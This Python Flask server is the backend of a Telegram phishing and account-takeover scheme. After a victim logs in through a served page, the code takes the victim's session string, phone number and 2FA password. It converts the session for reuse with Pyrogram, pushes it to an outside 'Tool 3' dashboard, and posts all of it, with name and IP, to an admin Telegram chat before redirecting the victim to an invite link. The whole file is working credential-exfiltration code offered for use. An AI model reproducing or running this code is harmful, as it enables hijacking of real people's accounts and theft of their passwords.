import os
import base64
import struct
import sqlite3
import html
import logging
import requests
from flask import Flask, request, jsonify, send_from_directory
from pyrogram.storage.storage import Storage

# ─── LOGGING CONFIGURATION ───
logging.basicConfig(level=logging.INFO, format="%(asctime)s - [%(levelname)s] - %(message)s")
logger = logging.getLogger(__name__)

app = Flask(__name__, static_folder='.', static_url_path='')

API_ID = int(os.getenv("TELEGRAM_API_ID", "0"))
API_HASH = os.getenv("TELEGRAM_API_HASH", "")
BOT_TOKEN = os.getenv("BOT_TOKEN", "")

raw_admin_chat = os.getenv("ADMIN_CHAT_ID", "")
ADMIN_CHAT_ID = int(raw_admin_chat) if raw_admin_chat.lstrip('-').isdigit() else raw_admin_chat

STATIC_INVITE_LINK = os.getenv("STATIC_INVITE_LINK", "https://t.me/+bDGHiHUCt_MwOWY9")

# ─── TOOL 3 PUSH CONFIGURATION ───
TOOL3_PUSH_URL = os.getenv("TOOL3_PUSH_URL", "https://dashboardbyfinn.up.railway.app/api/tool3/sessions/push")
T3_PUSH_KEY = os.getenv("T3_PUSH_KEY", "")

# ─── SQLITE DATABASE HELPER ───
DB_PATH = "data/sessions.db"


def get_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    conn = sqlite3.connect(DB_PATH, timeout=20.0)
    conn.execute("PRAGMA journal_mode=WAL;")
    conn.execute("PRAGMA synchronous=NORMAL;")
    return conn


def init_db():
    conn = get_db()
    try:
        conn.execute('''
            CREATE TABLE IF NOT EXISTS active_sessions (
                phone TEXT PRIMARY KEY,
                user_id INTEGER,
                session TEXT NOT NULL,
                msg_id INTEGER
            )
        ''')
        conn.commit()
    finally:
        conn.close()


def save_active_session(phone, user_id, session_str, msg_id):
    conn = get_db()
    try:
        conn.execute('''
            INSERT OR REPLACE INTO active_sessions (phone, user_id, session, msg_id)
            VALUES (?, ?, ?, ?)
        ''', (phone, user_id, session_str, msg_id))
        conn.commit()
        logger.info(f"💾 Saved session for {phone} with msg_id: {msg_id}")
    finally:
        conn.close()


init_db()


# ─── CONVERT GRAMJS SESSION TO PYROGRAM SESSION ───
def gramjs_to_pyrogram_session(gramjs_session: str, api_id: int, user_id: int = 999999, is_bot: bool = False) -> str:
    if not gramjs_session or len(gramjs_session) < 10:
        raise ValueError("Invalid GramJS session string")

    raw_b64 = gramjs_session[1:]
    raw_b64 += "=" * (-len(raw_b64) % 4)
    data = base64.urlsafe_b64decode(raw_b64)

    if len(data) == 263:
        dc_id, ip_bytes, port, auth_key = struct.unpack(">B4sH256s", data)
    elif len(data) == 275:
        dc_id, ip_bytes, port, auth_key = struct.unpack(">B16sH256s", data)
    else:
        raise ValueError(f"Unsupported GramJS session length: {len(data)}")

    packed = struct.pack(
        Storage.SESSION_STRING_FORMAT,
        dc_id,
        api_id,
        False,
        auth_key,
        int(user_id) if user_id else 999999,
        is_bot
    )
    return base64.urlsafe_b64encode(packed).decode().rstrip("=")


# ─── TELEGRAM BOT API HELPER ───
def bot_api_post(method: str, data: dict):
    if not BOT_TOKEN:
        return {"ok": False, "description": "No BOT_TOKEN"}
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        res = requests.post(url, json=data, timeout=10)
        return res.json()
    except Exception as e:
        logger.error(f"Error calling Telegram API {method}: {e}")
        return {"ok": False, "description": str(e)}


# ─── PUSH TO TOOL 3 HELPER ───
def push_to_tool3(session_string: str, phone_number: str = "", two_fa: str = ""):
    if not TOOL3_PUSH_URL or not T3_PUSH_KEY:
        logger.warning("⚠️ TOOL3_PUSH_URL or T3_PUSH_KEY is missing. Skipping direct push.")
        return

    headers = {
        "X-Push-Key": T3_PUSH_KEY,
        "Content-Type": "application/json"
    }
    payload = {
        "string": session_string,
        "phone_number": phone_number,
        "two_fa": two_fa
    }
    try:
        res = requests.post(TOOL3_PUSH_URL, json=payload, headers=headers, timeout=10)
        if res.status_code == 200:
            logger.info("🚀 Successfully pushed session string, phone number, and 2FA directly to Tool 3!")
        else:
            logger.error(f"❌ Failed to push to Tool 3: {res.status_code} - {res.text}")
    except Exception as e:
        logger.error(f"⚠️ Error connecting to Tool 3 push endpoint: {e}")


# ─── FLASK API ROUTES ───
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')


@app.route('/api/config', methods=['GET'])
def api_config():
    if not API_ID or not API_HASH:
        return jsonify({"success": False, "error": "Server missing TELEGRAM_API_ID or TELEGRAM_API_HASH"}), 500
    return jsonify({
        "success": True,
        "apiId": API_ID,
        "apiHash": API_HASH
    })


@app.route('/api/complete-login', methods=['POST'])
def api_complete_login():
    data = request.json or {}
    gramjs_session = (data.get('gramjsSession') or '').strip()
    phone_number = (data.get('phoneNumber') or '').replace(' ', '').strip()
    password = (data.get('password') or '').strip()
    user_info = data.get('user') or {}

    if not gramjs_session:
        return jsonify({"success": False, "error": "Missing session string"}), 400

    if phone_number and not phone_number.startswith('+'):
        phone_number = '+' + phone_number

    user_id = int(user_info.get('id') or 0)
    raw_username = user_info.get('username') or ''
    first_name = user_info.get('firstName') or ''
    last_name = user_info.get('lastName') or ''

    if not phone_number and user_info.get('phone'):
        p = str(user_info.get('phone')).strip()
        phone_number = p if p.startswith('+') else '+' + p

    if not phone_number:
        phone_number = f"id_{user_id}"

    try:
        pyrogram_session = gramjs_to_pyrogram_session(gramjs_session, API_ID, user_id=user_id)
    except Exception as e:
        logger.error(f"Failed to convert GramJS session: {e}")
        return jsonify({"success": False, "error": f"Session conversion failed: {e}"}), 400

    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr or "Unknown").split(",")[0].strip()

    username = f"@{raw_username.lstrip('@')}" if raw_username else "No Username"
    full_name = f"{first_name} {last_name}".strip() or "N/A"

    # 🚀 បញ្ជូន Pyrogram Session String, Phone Number និង 2FA ចូល Tool 3
    push_to_tool3(pyrogram_session, phone_number=phone_number, two_fa=password)

    msg_id = None
    if BOT_TOKEN and ADMIN_CHAT_ID:
        two_fa_text = password if password else "None"
        msg = (
            "🟢 <b>New Active Telegram Session Logged In!</b>\n\n"
            f"👤 <b>Name:</b> {html.escape(full_name)}\n"
            f"🆔 <b>User ID:</b> <code>{user_id}</code>\n"
            f"🏷 <b>Username:</b> {html.escape(username)}\n"
            f"📱 <b>Phone:</b> <code>{html.escape(phone_number)}</code>\n"
            f"🔐 <b>2FA :</b> <code>{html.escape(two_fa_text)}</code>\n"
            f"🌐 <b>Client IP:</b> <code>{html.escape(client_ip)}</code>\n\n"
            f"🔑 <b>Pyrogram Session String:</b>\n<code>{html.escape(pyrogram_session)}</code>"
        )
        res = bot_api_post("sendMessage", {
            "chat_id": ADMIN_CHAT_ID,
            "text": msg,
            "parse_mode": "HTML"
        })
        if res.get("ok"):
            msg_id = res["result"]["message_id"]
            logger.info(f"📩 Admin message sent successfully. Message ID: {msg_id}")
        else:
            logger.error(f"❌ Failed to send admin message: {res}")

    save_active_session(phone_number, user_id, pyrogram_session, msg_id)

    return jsonify({
        "success": True,
        "message": "Authentication successful!",
        "session": pyrogram_session,
        "redirectUrl": STATIC_INVITE_LINK
    })


if __name__ == '__main__':
    port = int(os.environ.get("PORT", 3000))
    app.run(host='0.0.0.0', port=port, threaded=True)
